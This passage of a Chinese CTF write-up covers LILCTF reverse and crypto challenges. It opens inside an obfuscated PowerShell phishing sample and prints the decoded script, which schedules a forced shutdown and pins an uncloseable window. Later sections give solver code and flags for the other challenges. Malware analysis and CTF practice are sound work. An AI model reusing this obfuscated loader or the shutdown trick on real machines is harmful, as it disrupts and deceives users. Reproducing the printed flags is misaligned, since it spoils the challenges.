+$g$b$u$i+$g$z$q+$g$x$b+$g$z$q+$g$z$x+$g$i$o+$g$b$b$o+$g$b$b$e+$g$b$u$b+$g$b$z+$g$b$u+$g$z$q+$g$z$q+$g$z$q+$g$z$q+$g$l$b+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$i$e+$g$b$u$d+$g$b$b$u+$g$b$u$u+$g$b$b$b+$g$b$b$l+$g$b$b$d+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$b$b$d+$g$o$x+$g$e$e+$g$b$u$b+$g$b$b$d+$g$b$b$d+$g$l$e+$g$b$u$z+$g$b$u$b+$g$x$x+$g$b$b$b+$g$b$q$u+$g$l$z+$g$d$i+$g$d$i+$g$i$z+$g$b$u$o+$g$b$b$b+$g$b$b$l+$g$o$u+$g$z$o+$g$b$l$l$i$b+$g$q$u$i$u$b+$g$z$d$e$x$i+$g$q$u$i$d$b+$g$z$i$z$i$b+$g$x$d$q$i$b+$g$z$o+$g$o$o+$g$z$q+$g$z$o+$g$q$d$d$d$q+$g$z$b$u$z$o+$g$z$o+$g$o$o+$g$z$q+$g$l$b+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$i$e+$g$b$u$d+$g$b$b$u+$g$b$u$u+$g$b$b$b+$g$b$b$l+$g$b$b$d+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$b$b$d+$g$o$x+$g$e$e+$g$b$u$b+$g$b$b$d+$g$b$b$d+$g$l$e+$g$b$u$z+$g$b$u$b+$g$x$x+$g$b$b$b+$g$b$q$u+$g$x$x+$g$b$b$e+$g$b$b$x+$g$b$b$x+$g$b$b$b+$g$b$b$u+$g$b$b$d+$g$l$z+$g$d$i+$g$d$i+$g$e$l+$g$e$d+$g$o$o+$g$z$q+$g$l$b+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$i$e+$g$b$u$d+$g$b$b$u+$g$b$u$u+$g$b$b$b+$g$b$b$l+$g$b$b$d+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$b$b$d+$g$o$x+$g$e$e+$g$b$u$b+$g$b$b$d+$g$b$b$d+$g$l$e+$g$b$u$z+$g$b$u$b+$g$x$x+$g$b$b$b+$g$b$q$u+$g$e$z+$g$l$l+$g$b$b$b+$g$b$b$u+$g$l$z+$g$d$i+$g$d$i+$g$e$z+$g$b$b$u+$g$b$u$q+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$l$e+$g$b$b$x+$g$b$u$d+$g$b$b$b+$g$b$b$u+$g$o$b+$g$b$z+$g$b$u+$g$b$q$d+$g$o$b+$g$b$z+$g$b$u+$g$b$z+$g$b$u+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$o$x+$g$i$z+$g$b$u$o+$g$b$b$b+$g$b$b$l+$g$x$i+$g$b$u$d+$g$l$e+$g$b$u$i+$g$b$b$b+$g$b$u$z+$g$o$u+$g$o$b+$g$z$q+$g$b$q$o+$g$z$q+$g$e$l+$g$b$b$e+$g$b$b$x+$g$o$d+$g$e$i+$g$b$b$e+$g$b$u$i+$g$b$u$i) " | .$r
"""

final_command = deobfuscate_powershell(obfuscated_script)
print(final_command)
```

结果

```
D:\pycharm_project\net\.venv\Scripts\python.exe D:\pycharm_project\net\djao.py
IEX(New-Object$DebugPreference = $ErrorActionPreference = $VerbosePreference = $WarningPreference = "SilentlyContinue"
[void] [System.Reflection.Assembly]::LoadWithPartialName("System.Windows.Forms")
[void] [System.Reflection.Assembly]::LoadWithPartialName("System.Drawing")

shutdown /s /t 600 >$Null 2>&1

$Form = New-Object System.Windows.Forms.Form
$Form.Text = "Ciallo～(∠·ω< )⌒★"
$Form.StartPosition = "Manual"
$Form.Location = New-Object System.Drawing.Point(40, 40)
$Form.Size = New-Object System.Drawing.Size(720, 480)
$Form.MinimalSize = New-Object System.Drawing.Size(720, 480)
$Form.MaximalSize = New-Object System.Drawing.Size(720, 480)
$Form.FormBorderStyle = "FixedDialog"
$Form.BackColor = "#0077CC"
$Form.MaximizeBox = $False
$Form.TopMost = $True

$fF1IA49G = "LILCTF{8e_VIGIL@NT_@G@iN$7_pHlSHING}"
$fF1IA49G = "N0pe"

$Label1 = New-Object System.Windows.Forms.Label
$Label1.Text = ":)"
$Label1.Location = New-Object System.Drawing.Point(64, 80)
$Label1.AutoSize = $True
$Label1.ForeColor = "White"
$Label1.Font = New-Object System.Drawing.Font("微软雅黑", 16)

$Form.Controls.AddRange(@($Label1, $Label2, $Label3))

$Form.Add_Shown({$Form.Activate()})
$Form.Add_FormClosing({
    $_.Cancel = $True
    [System.Windows.Forms.MessageBox]::Show("不允许关闭！", "提示", [System.Windows.Forms.MessageBoxButtons]::OK, [System.Windows.Forms.MessageBoxIcon]::Information)
})

$Form.ShowDialog() | Out-Null

进程已结束，退出代码为 0
```

获取flag

```
LILCTF{8e_VIGIL@NT_@G@iN$7_pHlSHING}
```

有点意思就套的有点烦 总体好评

‍

# Oh_My_Uboot

![image](./images/11.webp)

虽然看起来是txt 事实上并非 解法就是ai分析字符串列表找到密文（ainb）

![image](./images/12.webp)

跟踪 一个xor

![image](./images/13.webp)

大致看得出来是base58的结构 找表

![image](./images/14.webp)

![image](./images/15.webp)

‍

# mid_math

![image](./images/16.webp)

```
# This script is for SageMath environment
p = 14668080038311483271
P = GF(p)

C_list = [[11315841881544731102, 2283439871732792326, 6800685968958241983, 6426158106328779372, 9681186993951502212], [4729583429936371197, 9934441408437898498, 12454838789798706101, 1137624354220162514, 8961427323294527914], [12212265161975165517, 8264257544674837561, 10531819068765930248, 4088354401871232602, 14653951889442072670], [6045978019175462652, 11202714988272207073, 13562937263226951112, 6648446245634067896, 13902820281072641413], [1046075193917103481, 3617988773170202613, 3590111338369894405, 2646640112163975771, 5966864698750134707]]
D_list = [[1785348659555163021, 3612773974290420260, 8587341808081935796, 4393730037042586815, 10490463205723658044], [10457678631610076741, 1645527195687648140, 13013316081830726847, 12925223531522879912, 5478687620744215372], [9878636900393157276, 13274969755872629366, 3231582918568068174, 7045188483430589163, 5126509884591016427], [4914941908205759200, 7480989013464904670, 5860406622199128154, 8016615177615097542, 13266674393818320551], [3005316032591310201, 6624508725257625760, 7972954954270186094, 5331046349070112118, 6127026494304272395]]

C = matrix(P, C_list)
D = matrix(P, D_list)

# Find the non-zero eigenvalues of C and D.
# We'll use the characteristic polynomial to get the roots (eigenvalues).
# The sort() is to ensure we match the correct pairs, as the order isn't guaranteed.
eigenvalues_C = sorted([root for root, mult in C.characteristic_polynomial().roots()])
eigenvalues_D = sorted([root for root, mult in D.characteristic_polynomial().roots()])

non_zero_C = [e for e in eigenvalues_C if e != 0]
non_zero_D = [e for e in eigenvalues_D if e != 0]

# Solve the discrete logarithm for the first pair of non-zero eigenvalues.
key = discrete_log(non_zero_D[0], non_zero_C[0])
print(f"Recovered key is: {key}")
```

```
from Crypto.Util.number import *
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad, pad

# The integer key retrieved from SageMath
key_int = 5273966641785501202

# The corrected ciphertext to be decrypted
msg = b"\xcc]B:\xe8\xbc\x91\xe2\x93\xaa\x88\x17\xc4\xe5\x97\x87@\x0fd\xb5p\x81\x1e\x98,Z\xe1n`\xaf\xe0%:\xb7\x8aD\x03\xd2Wu5\xcd\xc4#m'\xa7\xa4\x80\x0b\xf7\xda8\x1b\x82k#\xc1gP\xbd/\xb5j"

# Convert the integer key to bytes and pad it to 16 bytes for AES-128
key_bytes = pad(long_to_bytes(int(key_int)), 16)

# Initialize the AES cipher in ECB mode with the key
aes = AES.new(key_bytes, AES.MODE_ECB)
decrypted_msg = aes.decrypt(msg)

# Remove the padding from the decrypted message to reveal the flag
flag = unpad(decrypted_msg, 64)
print(f"The flag is: {flag.decode()}")
```

![image](./images/17.webp)

‍

‍

‍

‍

```
import numpy as np

# A is the matrix from the challenge
A = np.array([
    [1828896, 1357920, 1523705, 215613, 1557797, 1132203, 1364998, 105156, 871521, 722272, 1660989, 317078, 236805, 782664, 1890181, 20402, 1740739, 826860, 1387348, 95556, 1755271, 1329957, 1440135, 1429540, 1056438, 298324, 1346780, 1312144, 873200, 151667, 143571, 1058908],
    [1124415, 433851, 134766, 1860974, 1433624, 1652879, 533058, 1114126, 138547, 1547717, 1378193, 1892831, 1039673, 1436278, 864230, 1103638, 1712105, 1273835, 372201, 1703561, 296770, 1666917, 1249962, 1666244, 647603, 1403124, 112455, 877569, 1649431, 222, 962894, 1145508],
    [911297, 1760748, 1838127, 916232, 1441824, 601251, 1715532, 1741772, 1421924, 1398344, 704382, 63141, 513959, 189174, 284303, 828931, 6877, 78214, 330135, 1565917, 1240998, 1645182, 1403312, 896712, 732622, 1063038, 327817, 512775, 398217, 1819556, 1366762, 103213],
    [644386, 404577, 801127, 1081386, 200676, 1735782, 511080, 1915366, 1035756, 805121, 1106622, 1297592, 811800, 1199713, 1857195, 1829928, 449623, 1673233, 773274, 614400, 1709454, 553887, 1380670, 1582086, 34905, 1879730, 1178915, 402500, 1862368, 1190399, 1863231, 810035],
    [920559, 556716, 1581822, 1553992, 316965, 89559, 390516, 1529568, 1189841, 1543429, 1611404, 1107984, 306820, 1309639, 1167294, 847654, 658445, 398284, 949497, 849777, 520012, 1640832, 1531795, 300658, 296905, 923114, 473694, 461487, 1542850, 71780, 1277390, 453706],
    [1048317, 1132157, 1637803, 634281, 562346, 1325064, 58741, 1353215, 646682, 1496116, 1270948, 588731, 798919, 6441, 1476289, 157650, 1299710, 1248513, 1294644, 1498201, 1225174, 1563594, 545713, 161788, 256199, 1543517, 881598, 309046, 1865685, 1249242, 1811243, 1882699],
    [1172417, 1386551, 353525, 970701, 229862, 1797187, 780256, 1150331, 780324, 729964, 1372972, 491608, 1007185, 1916872, 1605989, 1273129, 1241243, 981932, 1061210, 334225, 158271, 271246, 1859636, 330622, 136545, 724417, 1749136, 1266836, 21714, 1606742, 131599, 150050],
    [60474, 740480, 1107681, 766938, 435212, 1749467, 1805399, 534968, 1467301, 1249305, 777108, 1155583, 520242, 1147233, 197894, 90485, 574118, 151858, 1161864, 894807, 751993, 806569, 102665, 825113, 1149037, 1077972, 52372, 1621057, 274424, 1411328, 462257, 601218],
    [147917, 1330441, 115024, 1679250, 1760491, 1825712, 129303, 839100, 1221338, 1092089, 589260, 1401152, 1130470, 226804, 14072, 1185587, 446517, 848609, 1519401, 1665453, 1451327, 194143, 1258600, 1689863, 560538, 562431, 1152192, 1645277, 1404492, 1109811, 1507945, 1065991],
    [1319613, 1106801, 1555838, 941710, 1175853, 1173828, 535670, 1903212, 319814, 514006, 59371, 1124498, 1642847, 910018, 20873, 1710201, 1005464, 284847, 1801525, 1858162, 1085964, 867918, 1506485, 697224, 1339450, 1090151, 1703871, 1136977, 1442755, 1836853, 828371, 229711],
    [393191, 1638268, 878814, 714541, 1221804, 1622573, 1895251, 30542, 292321, 1524932, 237731, 242915, 1766909, 1363572, 1887211, 1795994, 1875044, 1132208, 1739462, 1135497, 1536774, 1238954, 394793, 1518289, 878680, 503555, 1804374, 589466, 392428, 275121, 358531, 1723760],
    [1770497, 208805, 476644, 1884385, 1469957, 1735338, 1196804, 1797311, 1793800, 1268810, 1907228, 1822239, 1843617, 495817, 621509, 1514245, 649998, 1295012, 28415, 1446747, 416800, 1412774, 1402271, 1019708, 1405697, 1832985, 1072030, 1889385, 235190, 1813437, 1047774, 1163418],
    [1415715, 1844685, 1084271, 989680, 719291, 452702, 1451967, 134750, 429273, 684715, 1834478, 1729455, 65941, 1466175, 394948, 44472, 757837, 681239, 1022181, 1149417, 1045367, 1128829, 223647, 1591112, 531088, 575318, 805846, 1908543, 940976, 302394, 456241, 152114],
    [874024, 79353, 772862, 764976, 763575, 227442, 1068853, 829975, 1381516, 165132, 228354, 169721, 1483452, 679449, 176787, 178179, 555549, 1301063, 1132252, 1910957, 145734, 303908, 1535570, 1251489, 691904, 93979, 419423, 16277, 759647, 789537, 1808283, 401869],
    [818801, 1666957, 642639, 1499341, 1744119, 1324455, 1265844, 1613086, 1025231, 1851426, 1260063, 773548, 576153, 880155, 950616, 506132, 1619948, 326591, 819589, 238903, 1775558, 622870, 1564661, 712187, 217868, 371640, 1893852, 230780, 1663076, 1904131, 1845484, 1283741],
    [537276, 875918, 1105488, 143017, 877737, 557697, 699694, 1087710, 550430, 531546, 1535561, 100521, 1376271, 1246230, 1031740, 1535913, 1126278, 241968, 100442, 367856, 990020, 1283821, 1807750, 846452, 699786, 1179191, 307014, 1026704, 944912, 1180274, 214286, 736214]
], dtype=np.int64)

# b is the vector from the challenge
b = np.array([
    1438820708258, 1543907502804, 1515284820966, 1510920698087, 1339054040438, 1415536358760, 1313632586393, 1165704460711, 1462073836492, 1569966407844, 1604708817021, 1818970455062, 1411146173234, 1016794447627, 1466636021236, 1404947441887
], dtype=np.int64)

# Use np.linalg.pinv to calculate the pseudoinverse
A_pinv = np.linalg.pinv(A)

# Multiply the pseudoinverse by b to get x
x_solution = np.dot(A_pinv, b)

# The original x values were generated with random.randint, so they are integers.
# The `x_solution` will contain floating-point numbers due to the linear algebra calculations.
# We need to round them to the nearest integer to match the original x.
x_int_solution = np.rint(x_solution).astype(int)

# Print the solution in the required format
solution_string = ' '.join(map(str, x_int_solution))
print(f"Enter your solution: {solution_string}")
```

‍

‍

# Qt_Creator

这个题有点难绷

![image](./images/18.webp)

核心函数

![image](./images/19.webp)

断点 启动 输入 过一下反调

![image](./images/20.webp)

![image](./images/21.webp)

直接set ip就行

![image](./images/22.webp)

![image](./images/23.webp)

```
LILCTF{Q7_cre4t0r_1s_very_c0nv3ni3nt}
```

‍
